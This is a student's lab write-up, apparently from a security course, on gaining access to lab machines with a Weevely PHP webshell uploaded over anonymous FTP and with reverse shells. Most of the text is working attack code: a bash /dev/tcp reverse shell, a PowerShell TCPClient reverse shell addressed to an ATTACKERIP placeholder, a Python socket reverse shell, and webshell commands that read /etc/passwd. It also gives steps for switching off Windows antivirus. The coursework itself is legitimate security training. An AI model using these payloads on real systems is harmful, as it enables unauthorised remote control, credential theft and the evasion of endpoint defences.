# Class Activity 8.1 - Weevely

### Setup
```bash
weevely generate (password) webshell.php

# Uploading to Target Server
ftp anonymous@10.0.5.25 # then hit enter to login
cd upload
put webshell.php # your name of webshell you created
```
<img width="724" height="81" alt="image" src="https://github.com/user-attachments/assets/7b8a4e17-8fa0-4e71-9705-f382ccf2be43" />
<img width="405" height="210" alt="image" src="https://github.com/user-attachments/assets/fb41ae1d-ad9e-4f82-902e-8468828f62c9" />
<img width="901" height="170" alt="image" src="https://github.com/user-attachments/assets/1a85b46b-4e1f-4c02-a425-2a82e6bf7b7f" />

Afterwards:

`weevely http://10.0.5.25/upload/webshell.php (password)`

<img width="698" height="313" alt="image" src="https://github.com/user-attachments/assets/17735ea5-9d73-4284-8f9e-431c4092e1e3" />

I'm in.  
From here you have complete access inside the server and are free to do whatever you want. Below I was able to cat the /etc/passwd file.  
<img width="449" height="147" alt="image" src="https://github.com/user-attachments/assets/9db6ffdc-4053-453f-b961-122fea218ae5" />

## Reflection
This was a great tool to get familiar with, it helps a lot with getting familiar uploading weevely PHP agent to a target web server to get remote shell access to it. At first it was a bit confusing with navigating through but it is super simple.

# Class Activity 8.2 - Web Shells

We need to know how to take advantage of our shells. No matter where we upload them, here's how we can use them.
```bash
nc -nvlp 4449
```
`nvlp` is for netcat to not resolve specific domain names, activating verbose printing, listening and doing so on a specific port. We used 4449.
Login to rocky with cyber.local credentials `dylan.pallatroni@cyber.local@10.0.17.200`

Once logged in, make sure you have another terminal open with the netcat command listening. Run `/bin/bash -i >& /dev/tcp/10.0.17.XXX/4449 -0>&1` but replace `XXX` with the last numbers in your IP address. Once you run this command you should be reversed connected in from the other terminal.

## Script
Create this script below in a `.php` file.
```
/bin/bash -i >& /dev/tcp/10.0.17.XXX/4449 -0>&1
```
This allows us to use bash, so we can echo it locally and upload it to a vulnerable server.
```
ftp anonymous@10.0.5.25 # hit enter to login
bin
cd upload
put myscriptfile.php
exit
```
We should also give it all permissions with `chmod 777`.
`curl http://10.0.5.25/upload/webshell.php?cmd=chmod+777+./myscriptfile.php`

Afterwards you can run your script:
`curl http://10.0.5.25/upload/webshell.php?cmd=./myscriptfile.php`

Make sure you have a netcat running in another terminal listening for port 4449:
<img width="463" height="147" alt="image" src="https://github.com/user-attachments/assets/2c921c0e-021f-447f-9b19-40ae4b903ef0" />


## Windows PowerShell Reverse Shell
We can also access our windows box using reverse shell too! With this helpful command:
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
**Replace ATTACKERIP & ATTACKERPORT with your kali IP and the port you used with netcat (4449)**

The windows antivirus is superior so we have to disable it.
1. Settings
2. Update & Security
3. Windows Security
4. Virus and threat protection > Settings
5. Real time protection > SWITCH OFF

Now run the netcat command in kali, then switch to windows and run the command above with the correct IP and port. You should not have access to your windows box from kali.

<img width="446" height="151" alt="image" src="https://github.com/user-attachments/assets/752c7624-d65b-4668-8fc0-4020fde5e801" />


## Python!
Login to your SEC350 rocky with your cyberlocal creds: `____.____@cyber.local@10.0.17.200`

After logging in, run this command but replace XX with your kali IP and if you used a different port than **4449** then replace that as well.
```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.XX",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```
<img width="1133" height="77" alt="image" src="https://github.com/user-attachments/assets/b085a578-4d71-4792-991e-25e5c444cfc1" />


### Reflection
This lab was super helpful but very tedious. You have to make sure you run the netcat listener or else you won't be able to login!